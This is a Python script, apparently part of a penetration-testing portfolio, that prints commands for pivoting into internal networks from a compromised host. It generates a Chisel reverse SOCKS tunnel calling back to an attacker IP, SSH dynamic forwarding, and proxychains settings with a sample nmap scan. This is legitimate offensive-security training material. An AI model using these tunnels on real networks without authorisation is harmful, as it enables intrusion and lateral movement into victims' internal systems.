#!/usr/bin/env python3
"""
🌐 Network Pivot & Tunneling Helper
Part of the Enterprise VAPT Framework Portfolio Project.

This script acts as a configuration manager for common pivoting tools
like Chisel and SSH tunneling. Pivoting is a critical advanced skill for
security analysts to reach internal network segments from a compromised host.

Features:
- Generates Chisel server/client commands
- Configures SSH Local/Remote port forwarding
- Manages Proxychains configuration
- Validates connectivity to the pivot point
"""

import argparse
import os
import socket
from typing import Optional

class PivotHelper:
    def __init__(self):
        self.proxychains_path = "/etc/proxychains4.conf"

    def log(self, message, level="INFO"):
        print(f"[{level}] {message}")

    def generate_chisel_commands(self, attacker_ip: str, port: int = 8080):
        """Generate commands for Chisel (fast TCP/UDP tunnel)"""
        print("\n--- 🚀 Chisel Tunneling Configuration ---")

        # Server side (Attacker)
        server_cmd = f"sudo ./chisel server -p {port} --reverse"
        print(f"1. Run on Attacker Machine:\n   {server_cmd}")

        # Client side (Compromised Host)
        client_cmd = f"./chisel client {attacker_ip}:{port} R:socks"
        print(f"2. Run on Compromised Host:\n   {client_cmd}")

        print("\n[!] Result: A SOCKS5 proxy will be open on localhost:1080")

    def generate_ssh_tunnel(self, pivot_ip: str, local_port: int = 1080, remote_port: int = 22):
        """Generate SSH Local Port Forwarding command"""
        print("\n--- 🔑 SSH Dynamic Port Forwarding ---")

        # Local port forwarding (SOCKS proxy)
        ssh_cmd = f"ssh -D {local_port} -N -f user@{pivot_ip}"
        print(f"Command: {ssh_cmd}")
        print(f"\n[!] Result: Traffic sent to localhost:{local_port} will be pivoted through {pivot_ip}")

    def configure_proxychains(self, proxy_ip: str = "127.0.0.1", proxy_port: int = 1080):
        """Update proxychains config to use the pivot proxy"""
        print("\n--- ⛓️ Proxychains Configuration ---")

        try:
            # In a real scenario, we'd edit the file. For demo, we show the target line.
            target_line = f"socks5 {proxy_ip} {proxy_port}"
            print(f"Add this line to the end of {self.proxychains_path}:")
            print(f"  {target_line}")
            print("\nExample usage: proxychains nmap -sT -Pn 192.168.1.50")
        except Exception as e:
            self.log(f"Error: {str(e)}", "ERROR")

    def check_connectivity(self, ip: str, port: int):
        """Simple check to see if the pivot point is reachable"""
        try:
            with socket.create_connection((ip, port), timeout=3):
                self.log(f"Connectivity to {ip}:{port} SUCCESSFUL ✅")
        except (socket.timeout, ConnectionRefusedError, OSError):
            self.log(f"Connectivity to {ip}:{port} FAILED ❌", "ERROR")

def main():
    parser = argparse.ArgumentParser(description="Network Pivot & Tunneling Helper")
    parser.add_argument("--chisel", action="store_true", help="Generate Chisel commands")
    parser.add_argument("--ssh", action="store_true", help="Generate SSH tunnel commands")
    parser.add_argument("--proxy", action="store_true", help="Show Proxychains config")
    parser.add_argument("--check", help="Check connectivity (format: IP:PORT)")
    parser.add_argument("--ip", help="Attacker/Pivot IP address")

    args = parser.parse_args()
    helper = PivotHelper()

    if not args.ip and any([args.chisel, args.ssh]):
        print("[!] --ip is required for tunnel commands")
        return

    if args.chisel and args.ip:
        helper.generate_chisel_commands(args.ip)

    if args.ssh and args.ip:
        helper.generate_ssh_tunnel(args.ip)

    if args.proxy:
        helper.configure_proxychains()

    if args.check:
        try:
            ip, port = args.check.split(':')
            helper.check_connectivity(ip, int(port))
        except ValueError:
            print("[!] Invalid check format. Use IP:PORT (e.g. 127.0.0.1:1080)")

    if not any([args.chisel, args.ssh, args.proxy, args.check]):
        parser.print_help()

if __name__ == "__main__":
    main()
